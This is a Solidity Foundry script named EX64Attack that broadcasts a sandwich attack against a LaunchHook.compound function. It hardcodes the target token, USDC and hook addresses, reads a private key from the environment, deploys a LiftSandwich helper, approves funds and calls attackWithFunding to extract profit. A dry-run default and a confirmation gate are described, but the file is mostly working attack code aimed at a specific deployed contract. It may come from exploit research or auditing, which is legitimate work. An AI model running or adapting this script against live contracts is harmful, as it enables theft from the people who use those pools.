// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../src/LiftSandwich.sol";

interface Vm64 {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function addr(uint256 privateKey) external returns (address);
}
interface IERC20Approve {
    function approve(address spender, uint256 amount) external returns (bool);
}

/// @notice EX-64 guarded Foundry broadcast script for Arc LaunchHook.compound sandwich.
/// Default DRY_RUN=1 returns without any broadcast. Broadcast mode is gated by run.sh
/// (chain-id 5042, hook/factory codehash, live pending/cooldown, CONFIRM_BROADCAST,
/// ACKNOWLEDGE_NO_GO). Reads PRIVATE_KEY and RPC_URL from environment names only.
contract EX64Attack {
    Vm64 constant vm = Vm64(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant BIRDIE = 0x5EEAc08de1E49a049281DA67Eae4b90AeB9D0087;
    address constant USDC = 0x3600000000000000000000000000000000000000;
    address constant HOOK = 0xca55CDde6578F6f8113dd339520E13418Abc2acC;

    event AttackPlanned(
        address indexed caller,
        address token,
        uint256 frontQuoteIn,
        uint256 liquidityDelta,
        uint256 burnTokenAmount,
        uint256 maxQuote,
        string rpc
    );

    function run() external {
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        uint256 frontQuoteIn = vm.envOr("FRONT_QUOTE_IN", uint256(100_000_000));
        uint256 liquidityDelta = vm.envOr("LIQUIDITY_DELTA", uint256(3.72e16));
        uint256 burnTokenAmount = vm.envOr("BURN_TOKEN_AMOUNT", uint256(2.8239e25));
        uint256 maxQuote = vm.envOr("MAX_QUOTE", uint256(1e12));
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        string memory rpc = vm.envString("RPC_URL");
        address caller = pk != 0 ? vm.addr(pk) : address(0);
        emit AttackPlanned(caller, BIRDIE, frontQuoteIn, liquidityDelta, burnTokenAmount, maxQuote, rpc);

        if (dryRun) {
            return;
        }
        require(pk != 0, "PRIVATE_KEY required");
        vm.startBroadcast(pk);
        LiftSandwich helper = new LiftSandwich();
        require(IERC20Approve(USDC).approve(address(helper), frontQuoteIn), "approve");
        (int256 profit, uint256 gasUsed) = helper.attackWithFunding(
            BIRDIE, frontQuoteIn, liquidityDelta, burnTokenAmount, maxQuote
        );
        profit; gasUsed;
        vm.stopBroadcast();
    }
}
